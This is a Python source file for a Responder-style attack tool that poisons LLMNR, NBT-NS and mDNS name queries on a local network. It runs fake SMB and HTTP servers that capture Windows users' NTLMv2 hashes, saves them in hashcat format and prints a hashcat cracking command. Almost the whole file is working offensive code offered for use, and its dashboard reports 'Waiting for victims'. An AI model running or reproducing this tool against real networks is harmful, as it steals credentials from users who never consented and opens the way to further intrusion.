# PASTE THE ENTIRE LLMNR.PY CODE HERE
"""
modules/llmnr.py — LLMNR / NBT-NS / mDNS Poisoner
===================================================
Responder-style Windows name resolution poisoning.
Captures NTLMv1/v2 challenge-response hashes from Windows hosts
attempting to resolve names on the local network segment.

Protocols poisoned:
  LLMNR   — UDP 5355  multicast 224.0.0.252    (Windows Vista+)
  NBT-NS  — UDP 137   broadcast                (Windows XP+, legacy)
  mDNS    — UDP 5353  multicast 224.0.0.251    (Windows 10 1703+)

Attack flow:
  1. Victim queries for a non-existent hostname (e.g. \\FILESERVER)
  2. Real DNS fails → Windows falls back to LLMNR/NBT-NS/mDNS
  3. We respond claiming to be that host, pointing to our IP
  4. Victim initiates SMB/HTTP connection to us with NTLM auth
  5. We capture the NTLMv2 hash → offline crack with hashcat -m 5600

NTLMv2 hash format:
  user::domain:challenge:NTProofStr:blob
  Compatible with hashcat -m 5600 (NTLMv2) and -m 5500 (NTLMv1)
"""

import os
import sys
import time
import socket
import struct
import threading
import random
import string
import hashlib
import hmac
import binascii
from datetime import datetime
from collections import defaultdict

# ── ANSI ─────────────────────────────────────────────────────────────────────
R   = "\033[1;31m"
Y   = "\033[1;33m"
G   = "\033[1;32m"
C   = "\033[1;36m"
DIM = "\033[2m"
RST = "\033[0m"

BANNER = f"""{C}
  ╔══════════════════════════════════════════════════════════════════════════╗
  ║   LLMNR / NBT-NS / mDNS POISONER  v2.0  — NTLMv2 Hash Capture         ║
  ╚══════════════════════════════════════════════════════════════════════════╝{RST}"""

SAVE_DIR = "/tmp/wifi_captures/llmnr"


# ─────────────────────────────────────────────────────────────────────────────
# Utility
# ─────────────────────────────────────────────────────────────────────────────

def _get_local_ip(iface: str) -> str:
    import subprocess
    try:
        r = subprocess.run(
            f"ip addr show {iface} | grep 'inet ' | awk '{{print $2}}' | cut -d/ -f1 | head -1",
            shell=True, capture_output=True, text=True, timeout=5
        )
        ip = r.stdout.strip()
        if ip:
            return ip
    except Exception:
        pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "0.0.0.0"


def _random_challenge() -> bytes:
    return bytes(random.getrandbits(8) for _ in range(8))


# ─────────────────────────────────────────────────────────────────────────────
# LLMNR Protocol
# RFC 4795 — Link-Local Multicast Name Resolution
# ─────────────────────────────────────────────────────────────────────────────

class LLMNRPoisoner:
    """
    Listens on UDP 5355 multicast 224.0.0.252.
    Responds to every query with our IP to redirect victims.
    """

    MCAST_ADDR = "224.0.0.252"
    PORT       = 5355

    def __init__(self, our_ip: str, iface: str,
                 on_query_cb, filter_names: set = None):
        self.our_ip      = our_ip
        self.iface       = iface
        self.on_query    = on_query_cb
        self.filter      = filter_names   # None = respond to all
        self._stop       = threading.Event()
        self._sock       = None
        self.responses   = 0

    def _build_response(self, txid: int, qname_raw: bytes, our_ip: str) -> bytes:
        """
        Build LLMNR response packet.
        LLMNR header: ID(2) FLAGS(2) QDCOUNT(2) ANCOUNT(2) NSCOUNT(2) ARCOUNT(2)
        FLAGS: QR=1 (response), C=0, TC=0, T=0, RCODE=0
        """
        flags = 0x8000   # QR=1, response
        header = struct.pack("!HHHHHH",
                             txid,
                             flags,
                             1,    # QDCOUNT
                             1,    # ANCOUNT
                             0, 0)

        # Question section: QNAME + QTYPE(A=1) + QCLASS(IN=1)
        question = qname_raw + struct.pack("!HH", 1, 1)

        # Answer section: NAME + TYPE + CLASS + TTL + RDLENGTH + RDATA
        ip_bytes = socket.inet_aton(our_ip)
        answer   = qname_raw + struct.pack("!HHIH",
                                           1,      # TYPE A
                                           1,      # CLASS IN
                                           30,     # TTL 30s
                                           4) + ip_bytes

        return header + question + answer

    def _parse_llmnr_query(self, data: bytes):
        """
        Parse LLMNR query. Returns (txid, qname_str, qname_raw) or None.
        LLMNR uses DNS wire format for names.
        """
        if len(data) < 12:
            return None
        txid  = struct.unpack("!H", data[0:2])[0]
        flags = struct.unpack("!H", data[2:4])[0]

        if flags & 0x8000:   # QR bit set = this is a response, not a query
            return None

        # Parse QNAME starting at byte 12
        try:
            pos    = 12
            labels = []
            raw_start = pos
            while pos < len(data):
                length = data[pos]
                if length == 0:
                    pos += 1
                    break
                labels.append(data[pos+1:pos+1+length].decode("utf-8", errors="replace"))
                pos += 1 + length
            qname_str = ".".join(labels)
            qname_raw = data[raw_start:pos]
            return txid, qname_str, qname_raw
        except Exception:
            return None

    def _loop(self):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
            sock.settimeout(1.0)
            sock.bind(("", self.PORT))

            # Join LLMNR multicast group
            mreq = struct.pack("4s4s",
                               socket.inet_aton(self.MCAST_ADDR),
                               socket.inet_aton(self.our_ip))
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, mreq)
            self._sock = sock

            while not self._stop.is_set():
                try:
                    data, addr = sock.recvfrom(512)
                    src_ip, src_port = addr[0], addr[1]

                    if src_ip == self.our_ip:
                        continue

                    parsed = self._parse_llmnr_query(data)
                    if not parsed:
                        continue

                    txid, qname_str, qname_raw = parsed

                    # Apply filter
                    if self.filter and qname_str.lower() not in self.filter:
                        continue

                    self.on_query("LLMNR", src_ip, qname_str)

                    # Send poisoned response
                    resp = self._build_response(txid, qname_raw, self.our_ip)
                    sock.sendto(resp, (src_ip, src_port))
                    self.responses += 1

                except socket.timeout:
                    continue
                except Exception:
                    continue
        except Exception as e:
            pass
        finally:
            try:
                self._sock.close()
            except Exception:
                pass

    def start(self):
        t = threading.Thread(target=self._loop, daemon=True, name="llmnr")
        t.start()

    def stop(self):
        self._stop.set()


# ─────────────────────────────────────────────────────────────────────────────
# NBT-NS Protocol
# RFC 1001/1002 — NetBIOS Name Service
# ─────────────────────────────────────────────────────────────────────────────

class NBTNSPoisoner:
    """
    Listens on UDP 137, responds to NetBIOS Name Service queries.
    NBT-NS is broadcast-based — no multicast join needed.
    Encodes names using NetBIOS first-level encoding (half-byte per char).
    """

    PORT = 137

    def __init__(self, our_ip: str, iface: str, on_query_cb, filter_names: set = None):
        self.our_ip   = our_ip
        self.iface    = iface
        self.on_query = on_query_cb
        self.filter   = filter_names
        self._stop    = threading.Event()
        self.responses = 0

    @staticmethod
    def _decode_nbt_name(encoded: bytes) -> str:
        """Decode NBT first-level encoded name (half-byte per char)."""
        try:
            if len(encoded) < 32:
                return ""
            name = ""
            for i in range(0, 30, 2):
                c = chr(((encoded[i] - ord('A')) << 4) | (encoded[i+1] - ord('A')))
                name += c
            return name.rstrip()
        except Exception:
            return ""

    def _parse_nbt_query(self, data: bytes):
        """Parse NBT-NS query. Returns (txid, name_str) or None."""
        if len(data) < 12:
            return None
        try:
            txid  = struct.unpack("!H", data[0:2])[0]
            flags = struct.unpack("!H", data[2:4])[0]

            # QR bit 0 = query
            if flags & 0x8000:
                return None

            # Name starts at offset 13 (after opcode byte)
            pos = 13
            length = data[12]
            if pos + length > len(data):
                return None

            name_encoded = data[pos:pos+length]
            name_str     = self._decode_nbt_name(name_encoded)
            return txid, name_str
        except Exception:
            return None

    def _build_response(self, txid: int, name_encoded: bytes) -> bytes:
        """Build NBT-NS positive name query response."""
        flags   = 0x8500   # QR=1, AA=1, response
        ip_bytes = socket.inet_aton(self.our_ip)

        # Response RR: name + type(NB=0x0020) + class(IN=1) + ttl + rdlen + NB_FLAGS + IP
        rr = (bytes([len(name_encoded)]) + name_encoded +
              struct.pack("!HHIH", 0x0020, 0x0001, 300, 6) +
              struct.pack("!H", 0x0000) +   # NB_FLAGS: B-node, unique
              ip_bytes)

        header = struct.pack("!HHHHHH",
                             txid, flags,
                             1,   # QDCOUNT
                             1,   # ANCOUNT
                             0, 0)

        question = (bytes([len(name_encoded)]) + name_encoded +
                    struct.pack("!HH", 0x0020, 0x0001))

        return header + question + rr

    def _loop(self):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
            sock.settimeout(1.0)
            sock.bind(("", self.PORT))

            while not self._stop.is_set():
                try:
                    data, addr = sock.recvfrom(512)
                    src_ip = addr[0]

                    if src_ip == self.our_ip:
                        continue

                    parsed = self._parse_nbt_query(data)
                    if not parsed:
                        continue

                    txid, name_str = parsed
                    name_clean = name_str.strip()

                    if not name_clean:
                        continue
                    if self.filter and name_clean.upper() not in {f.upper() for f in self.filter}:
                        continue

                    self.on_query("NBT-NS", src_ip, name_clean)

                    # Extract encoded name from query for response
                    name_encoded = data[13:13 + data[12]]
                    resp = self._build_response(txid, name_encoded)
                    sock.sendto(resp, (src_ip, self.PORT))
                    self.responses += 1

                except socket.timeout:
                    continue
                except Exception:
                    continue
        except Exception:
            pass
        finally:
            try:
                sock.close()
            except Exception:
                pass

    def start(self):
        t = threading.Thread(target=self._loop, daemon=True, name="nbt-ns")
        t.start()

    def stop(self):
        self._stop.set()


# ─────────────────────────────────────────────────────────────────────────────
# mDNS Poisoner
# RFC 6762 — Multicast DNS
# ─────────────────────────────────────────────────────────────────────────────

class MDNSPoisoner:
    """
    Listens on UDP 5353 multicast 224.0.0.251.
    Responds to .local queries with our IP.
    """

    MCAST_ADDR = "224.0.0.251"
    PORT       = 5353

    def __init__(self, our_ip: str, iface: str, on_query_cb, filter_names: set = None):
        self.our_ip   = our_ip
        self.iface    = iface
        self.on_query = on_query_cb
        self.filter   = filter_names
        self._stop    = threading.Event()
        self.responses = 0

    def _parse_dns_name(self, data: bytes, offset: int):
        """Parse DNS wire-format name. Returns (name_str, new_offset)."""
        labels = []
        visited = set()
        pos = offset
        while pos < len(data):
            if pos in visited:
                break
            visited.add(pos)
            length = data[pos]
            if length == 0:
                pos += 1
                break
            if length & 0xC0 == 0xC0:   # compression pointer
                ptr = ((length & 0x3F) << 8) | data[pos+1]
                label, _ = self._parse_dns_name(data, ptr)
                labels.append(label)
                pos += 2
                break
            labels.append(data[pos+1:pos+1+length].decode("utf-8", errors="replace"))
            pos += 1 + length
        return ".".join(labels), pos

    def _encode_dns_name(self, name: str) -> bytes:
        out = b""
        for label in name.split("."):
            if not label:
                continue
            enc = label.encode("utf-8")
            out += bytes([len(enc)]) + enc
        return out + b"\x00"

    def _build_mdns_response(self, txid: int, qname: str) -> bytes:
        flags    = 0x8400   # QR=1, AA=1
        ip_bytes = socket.inet_aton(self.our_ip)
        qname_enc = self._encode_dns_name(qname)

        header   = struct.pack("!HHHHHH", txid, flags, 0, 1, 0, 0)
        answer   = (qname_enc +
                    struct.pack("!HHIH", 1, 1, 120, 4) +
                    ip_bytes)
        return header + answer

    def _loop(self):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
            sock.settimeout(1.0)
            sock.bind(("", self.PORT))

            mreq = struct.pack("4s4s",
                               socket.inet_aton(self.MCAST_ADDR),
                               socket.inet_aton(self.our_ip))
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, mreq)

            while not self._stop.is_set():
                try:
                    data, addr = sock.recvfrom(1024)
                    src_ip = addr[0]

                    if src_ip == self.our_ip:
                        continue
                    if len(data) < 12:
                        continue

                    txid  = struct.unpack("!H", data[0:2])[0]
                    flags = struct.unpack("!H", data[2:4])[0]
                    if flags & 0x8000:
                        continue

                    qdcount = struct.unpack("!H", data[4:6])[0]
                    if qdcount == 0:
                        continue

                    qname, pos = self._parse_dns_name(data, 12)
                    if not qname:
                        continue

                    if self.filter and qname.lower() not in self.filter:
                        continue

                    self.on_query("mDNS", src_ip, qname)

                    resp = self._build_mdns_response(txid, qname)
                    sock.sendto(resp, (self.MCAST_ADDR, self.PORT))
                    self.responses += 1

                except socket.timeout:
                    continue
                except Exception:
                    continue
        except Exception:
            pass
        finally:
            try:
                sock.close()
            except Exception:
                pass

    def start(self):
        t = threading.Thread(target=self._loop, daemon=True, name="mdns")
        t.start()

    def stop(self):
        self._stop.set()


# ─────────────────────────────────────────────────────────────────────────────
# NTLMv2 Capture Server (SMB/HTTP)
# ─────────────────────────────────────────────────────────────────────────────

class NTLMCaptureServer:
    """
    Minimal SMB-like TCP server that performs NTLM challenge-response
    authentication negotiation and captures NTLMv2 hashes.

    Listens on port 445 (SMB) and port 80 (HTTP NTLM).
    Does not implement full SMB — just enough to extract the hash.

    NTLMv2 hash format for hashcat -m 5600:
      username::domain:ServerChallenge:NTProofStr:blob
    """

    # NTLM Negotiate response (minimal, triggers Auth from client)
    # Type 2 challenge message
    _NTLM_SIG   = b"NTLMSSP\x00"
    _NTLM_TYPE2 = 2

    def __init__(self, our_ip: str, on_hash_cb, ports: list = None):
        self.our_ip    = our_ip
        self.on_hash   = on_hash_cb
        self.ports     = ports or [445, 80]
        self._stop     = threading.Event()
        self._servers  = []
        self.captures  = 0
        self._challenge_map = {}   # conn_id → challenge bytes

    def _make_ntlm_challenge(self, challenge: bytes) -> bytes:
        """Build NTLM Type 2 (Challenge) message."""
        target_name    = "WORKGROUP".encode("utf-16-le")
        target_name_len = len(target_name)

        # Minimal Type 2 structure
        # Signature(8) Type(4) TargetNameFields(8) NegotiateFlags(4)
        # ServerChallenge(8) Reserved(8) TargetInfoFields(8) ...
        flags = (
            0x00000001 |   # NTLMSSP_NEGOTIATE_UNICODE
            0x00000002 |   # NTLMSSP_NEGOTIATE_OEM
            0x00000004 |   # NTLMSSP_REQUEST_TARGET
            0x00000200 |   # NTLMSSP_NEGOTIATE_NTLM
            0x00008000 |   # NTLMSSP_NEGOTIATE_ALWAYS_SIGN
            0x00010000 |   # NTLMSSP_TARGET_TYPE_DOMAIN
            0x00800000 |   # NTLMSSP_NEGOTIATE_EXTENDED_SESSIONSECURITY
            0x20000000 |   # NTLMSSP_NEGOTIATE_128
            0x80000000     # NTLMSSP_NEGOTIATE_56
        )

        payload_offset = 56 + target_name_len
        msg = (
            self._NTLM_SIG +
            struct.pack("<I", self._NTLM_TYPE2) +
            struct.pack("<HHI",                       # TargetName fields
                        target_name_len, target_name_len, 56) +
            struct.pack("<I", flags) +
            challenge +                               # 8-byte server challenge
            b"\x00" * 8 +                            # reserved
            struct.pack("<HHI", 0, 0, payload_offset) +  # TargetInfo (empty)
            struct.pack("<HHI", 0, 0, 0) +          # Version
            target_name
        )
        return msg

    def _parse_ntlmv2(self, auth_msg: bytes, challenge: bytes) -> dict | None:
        """
        Parse NTLM Type 3 (Authentication) message.
        Extract username, domain, NTProofStr, blob for hashcat.
        """
        try:
            if not auth_msg.startswith(self._NTLM_SIG):
                return None
            msg_type = struct.unpack("<I", auth_msg[8:12])[0]
            if msg_type != 3:
                return None

            def _get_field(msg, offset):
                length = struct.unpack("<H", msg[offset:offset+2])[0]
                buf_off = struct.unpack("<I", msg[offset+4:offset+8])[0]
                return msg[buf_off:buf_off+length]

            # Field offsets in Type 3 message
            lm_resp      = _get_field(auth_msg, 12)
            nt_resp      = _get_field(auth_msg, 20)
            domain_bytes = _get_field(auth_msg, 28)
            user_bytes   = _get_field(auth_msg, 36)

            domain   = domain_bytes.decode("utf-16-le", errors="replace")
            username = user_bytes.decode("utf-16-le", errors="replace")

            if len(nt_resp) < 16:
                return None

            nt_proof_str = nt_resp[:16]    # NTProofStr = HMAC-MD5(NT_hash, challenge+blob)
            blob         = nt_resp[16:]    # The rest of NTResponse

            # hashcat format: user::domain:challenge_hex:ntproofstr_hex:blob_hex
            hashcat_line = (
                f"{username}::{domain}:"
                f"{challenge.hex()}:"
                f"{nt_proof_str.hex()}:"
                f"{blob.hex()}"
            )

            return {
                "username":     username,
                "domain":       domain,
                "challenge":    challenge.hex(),
                "ntproofstr":   nt_proof_str.hex(),
                "blob":         blob.hex(),
                "hashcat":      hashcat_line,
                "lm_response":  lm_resp.hex(),
            }
        except Exception:
            return None

    def _handle_http_client(self, conn, addr):
        """Handle HTTP NTLM authentication negotiation."""
        try:
            conn.settimeout(10)
            data = conn.recv(4096)
            if not data:
                return

            # Phase 1: client sends NTLM Negotiate (Type 1)
            if b"Authorization: NTLM" in data or b"Authorization: Negotiate" in data:
                # Extract Type 1 token
                import base64
                m = __import__("re").search(
                    rb"Authorization: (?:NTLM|Negotiate) ([A-Za-z0-9+/=]+)",
                    data, __import__("re").IGNORECASE
                )

                challenge = _random_challenge()
                self._challenge_map[id(conn)] = challenge
                challenge_b64 = __import__("base64").b64encode(
                    self._make_ntlm_challenge(challenge)
                ).decode()

                resp = (
                    f"HTTP/1.1 401 Unauthorized\r\n"
                    f"WWW-Authenticate: NTLM {challenge_b64}\r\n"
                    f"Content-Length: 0\r\n"
                    f"Connection: keep-alive\r\n\r\n"
                ).encode()
                conn.send(resp)

                # Phase 2: client sends NTLM Auth (Type 3)
                data2 = conn.recv(4096)
                if not data2:
                    return

                m2 = __import__("re").search(
                    rb"Authorization: (?:NTLM|Negotiate) ([A-Za-z0-9+/=]+)",
                    data2, __import__("re").IGNORECASE
                )
                if m2:
                    auth_bytes = __import__("base64").b64decode(m2.group(1))
                    result = self._parse_ntlmv2(auth_bytes, challenge)
                    if result:
                        result["src_ip"]   = addr[0]
                        result["protocol"] = "HTTP-NTLM"
                        result["port"]     = addr[1]
                        self.on_hash(result)
                        self.captures += 1
            else:
                # First contact — send 401 to trigger NTLM
                resp = (
                    "HTTP/1.1 401 Unauthorized\r\n"
                    "WWW-Authenticate: NTLM\r\n"
                    "Content-Length: 16\r\n\r\n"
                    "Authentication Required"
                ).encode()
                conn.send(resp)
        except Exception:
            pass
        finally:
            try:
                conn.close()
            except Exception:
                pass

    def _handle_smb_client(self, conn, addr):
        """
        Minimal SMB1 NTLM negotiation to capture challenge-response.
        Enough to extract NTLMv2 hash — not a full SMB implementation.
        """
        try:
            conn.settimeout(10)
            data = conn.recv(4096)
            if not data or len(data) < 4:
                return

            # SMB1 negotiate response
            # Just enough bytes to make Windows send an NTLM negotiate
            smb_neg_resp = bytes([
                0x00, 0x00, 0x00, 0x55,   # NetBIOS length
                0xFF, 0x53, 0x4D, 0x42,   # SMB magic
                0x72,                      # Negotiate
                0x00,                      # Error
                0x00, 0x00, 0x00, 0x00,   # NT status
                0x88,                      # Flags
                0x01, 0xC0,               # Flags2
                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  # extra
                0x00, 0x00, 0x00, 0x00,
                0x00, 0x00, 0xFF, 0xFF,   # TID, PID
                0xFF, 0xFF, 0xFF, 0xFF,   # UID, MID
                # Dialect index 0, security mode NTLM
                0x11, 0x00, 0x00,
                0x03,                      # Security mode
                0x01, 0x00,               # MaxMpxCount
                0x01, 0x00,               # MaxVCs
                0x00, 0x00, 0x04, 0x00,  # MaxBufferSize
                0x00, 0x00, 0x00, 0x00,  # MaxRawSize
                0x00, 0x00, 0x00, 0x00,  # SessionKey
                0x44, 0x00, 0x00, 0x00,  # Capabilities
                0x00, 0x00, 0x00, 0x00,  # SystemTime
                0x00, 0x00, 0x00, 0x00,
                0x00, 0x00,               # UTC offset
                0x00,                     # Key length 0
                0x00, 0x00,               # ByteCount
            ])
            conn.send(smb_neg_resp)

            # Read session setup (NTLM Negotiate Type 1)
            data2 = conn.recv(4096)
            if not data2:
                return

            # Find NTLMSSP in the packet
            ntlm_off = data2.find(b"NTLMSSP\x00")
            if ntlm_off < 0:
                return

            challenge = _random_challenge()
            challenge_msg = self._make_ntlm_challenge(challenge)

            # Build SMB session setup response with NTLM challenge
            # This is a simplified stub that embeds our challenge
            smb_challenge_resp = (
                b"\x00\x00" + struct.pack(">H", 4 + len(challenge_msg)) +
                b"\xFF\x53\x4D\x42" +   # SMB magic
                b"\x73" +               # Session setup
                b"\x00" * 4 +          # NT status: more processing required = 0xC0000016
                b"\x88\x01\xC0" +
                b"\x00" * 12 +
                b"\xFF\xFF\xFF\xFF\xFF\xFF" +
                b"\x03\x00" +          # WordCount
                b"\x00\xFF" +          # Action: guest
                struct.pack("<H", len(challenge_msg)) +
                struct.pack("<H", len(challenge_msg)) +
                challenge_msg
            )
            conn.send(smb_challenge_resp)

            # Read NTLM Auth (Type 3)
            data3 = conn.recv(4096)
            if not data3:
                return

            ntlm_off3 = data3.find(b"NTLMSSP\x00")
            if ntlm_off3 < 0:
                return

            auth_bytes = data3[ntlm_off3:]
            result = self._parse_ntlmv2(auth_bytes, challenge)
            if result:
                result["src_ip"]   = addr[0]
                result["protocol"] = "SMB-NTLM"
                result["port"]     = 445
                self.on_hash(result)
                self.captures += 1

        except Exception:
            pass
        finally:
            try:
                conn.close()
            except Exception:
                pass

    def _serve(self, port: int):
        try:
            srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.settimeout(1.0)
            srv.bind(("", port))
            srv.listen(10)
            self._servers.append(srv)

            handler = self._handle_http_client if port == 80 else self._handle_smb_client

            while not self._stop.is_set():
                try:
                    conn, addr = srv.accept()
                    t = threading.Thread(
                        target=handler,
                        args=(conn, addr),
                        daemon=True
                    )
                    t.start()
                except socket.timeout:
                    continue
                except Exception:
                    break
        except Exception:
            pass
        finally:
            try:
                srv.close()
            except Exception:
                pass

    def start(self):
        for port in self.ports:
            t = threading.Thread(
                target=self._serve, args=(port,),
                daemon=True, name=f"ntlm-{port}"
            )
            t.start()

    def stop(self):
        self._stop.set()


# ─────────────────────────────────────────────────────────────────────────────
# LLMNR Session — orchestrator + live dashboard
# ─────────────────────────────────────────────────────────────────────────────

class LLMNRSession:

    def __init__(self, iface: str, our_ip: str, filter_names: set = None):
        self.iface       = iface
        self.our_ip      = our_ip
        self.filter      = filter_names
        self._stop       = threading.Event()

        self.queries     = []    # list of (ts, proto, src_ip, name)
        self.hashes      = []    # list of hash dicts
        self._lock       = threading.Lock()

        # Responders
        self.llmnr  = LLMNRPoisoner(our_ip, iface, self._on_query, filter_names)
        self.nbt    = NBTNSPoisoner(our_ip, iface, self._on_query, filter_names)
        self.mdns   = MDNSPoisoner(our_ip, iface, self._on_query, filter_names)
        self.ntlm   = NTLMCaptureServer(our_ip, self._on_hash)

    def _on_query(self, proto: str, src_ip: str, name: str):
        ts = datetime.now().strftime("%H:%M:%S")
        with self._lock:
            self.queries.append((ts, proto, src_ip, name))
            if len(self.queries) > 500:
                self.queries = self.queries[-500:]

    def _on_hash(self, data: dict):
        ts = datetime.now().strftime("%H:%M:%S")
        data["ts"] = ts
        with self._lock:
            self.hashes.append(data)

        print(f"\n{R}  ╔═══════════════════════════════════════════════╗")
        print(f"  ║   NTLMv2 HASH CAPTURED!                       ║")
        print(f"  ╚═══════════════════════════════════════════════╝{RST}")
        print(f"  Time     : {ts}")
        print(f"  From     : {data.get('src_ip','?')}")
        print(f"  Protocol : {data.get('protocol','?')}")
        print(f"  User     : {G}{data.get('username','?')}\\{data.get('domain','?')}{RST}")
        print(f"\n  {C}Hashcat format (-m 5600):{RST}")
        print(f"  {Y}{data.get('hashcat','')}{RST}\n")
        print(f"  {DIM}Crack: hashcat -m 5600 hash.txt wordlist.txt -r rules/best64.rule{RST}\n")

        # Auto-save
        self._save_hashes()

    def _save_hashes(self):
        import json
        os.makedirs(SAVE_DIR, exist_ok=True)
        path = f"{SAVE_DIR}/hashes_{datetime.now().strftime('%Y%m%d')}.txt"
        with open(path, "a") as f:
            for h in self.hashes:
                f.write(h.get("hashcat", "") + "\n")

    def _render(self):
        with self._lock:
            q_list = list(self.queries[-12:])
            h_list = list(self.hashes[-5:])
            nq     = len(self.queries)
            nh     = len(self.hashes)

        os.system("clear")
        print(BANNER)
        print(f"\n  {DIM}{'─'*74}{RST}")
        print(f"  Interface  : {C}{self.iface}{RST}   "
              f"Our IP: {C}{self.our_ip}{RST}   "
              f"Filter: {C}{'ALL' if not self.filter else ','.join(self.filter)}{RST}")
        print(f"  Queries    : {nq}   "
              f"NTLMv2 hashes: {R if nh else G}{nh}{RST}")
        print(f"  Poisoners  : LLMNR({self.llmnr.responses}) "
              f"NBT-NS({self.nbt.responses}) "
              f"mDNS({self.mdns.responses})")
        print(f"  {DIM}{'─'*74}{RST}")

        print(f"\n  {C}RECENT QUERIES{RST}")
        print(f"  {'TIME':<10} {'PROTO':<8} {'SRC IP':<18} HOSTNAME")
        print(f"  {'─'*60}")
        for ts, proto, src_ip, name in q_list:
            print(f"  {DIM}{ts}{RST}  {proto:<8} {src_ip:<18} {name}")

        if h_list:
            print(f"\n  {R}CAPTURED HASHES{RST}")
            for h in h_list:
                print(f"  [{h['ts']}] {G}{h.get('username','?')}\\{h.get('domain','?')}{RST}  "
                      f"via {h.get('protocol','?')}")
                print(f"  {DIM}{h.get('hashcat','')[:80]}...{RST}")

        print(f"\n  Hashes saved to: {SAVE_DIR}/")
        print(f"  {DIM}Ctrl+C to stop{RST}")

    def run(self):
        os.makedirs(SAVE_DIR, exist_ok=True)
        print(f"  [*] Starting LLMNR poisoner...")
        self.llmnr.start()
        print(f"  [*] Starting NBT-NS poisoner...")
        self.nbt.start()
        print(f"  [*] Starting mDNS poisoner...")
        self.mdns.start()
        print(f"  [*] Starting NTLM capture server (ports 80, 445)...")
        self.ntlm.start()
        print(f"  {G}[✓] All poisoners active. Waiting for victims...{RST}")
        time.sleep(2)

        try:
            while not self._stop.is_set():
                self._render()
                time.sleep(2)
        except KeyboardInterrupt:
            pass
        finally:
            self.llmnr.stop()
            self.nbt.stop()
            self.mdns.stop()
            self.ntlm.stop()
            print(f"\n  {G}[✓] Poisoners stopped. "
                  f"{len(self.hashes)} hash(es) saved to {SAVE_DIR}/{RST}")


# ─────────────────────────────────────────────────────────────────────────────
# Public entry point
# ─────────────────────────────────────────────────────────────────────────────

def run_llmnr(iface: str, target: dict = None):
    os.system("clear")
    print(BANNER)
    print()

    if iface and "mon" in iface:
        import subprocess
        lan = iface.replace("mon", "")
        r   = subprocess.run(f"ip link show {lan} 2>/dev/null", shell=True,
                              capture_output=True)
        if r.returncode != 0:
            lan = subprocess.run(
                "ip route | awk '/default/{print $5}' | head -1",
                shell=True, capture_output=True, text=True
            ).stdout.strip() or "eth0"
    else:
        lan = iface or "eth0"

    our_ip = _get_local_ip(lan)
    print(f"  Interface : {C}{lan}{RST}   Our IP: {C}{our_ip}{RST}\n")

    print(f"  Filter hostnames? (empty = respond to ALL queries)")
    raw = input("  Hostnames (comma-sep, or Enter for all): ").strip()
    filter_names = None
    if raw:
        filter_names = {n.strip().upper() for n in raw.split(",") if n.strip()}

    print()
    session = LLMNRSession(lan, our_ip, filter_names)
    session.run()
    input("\n  Press Enter to return to menu...")
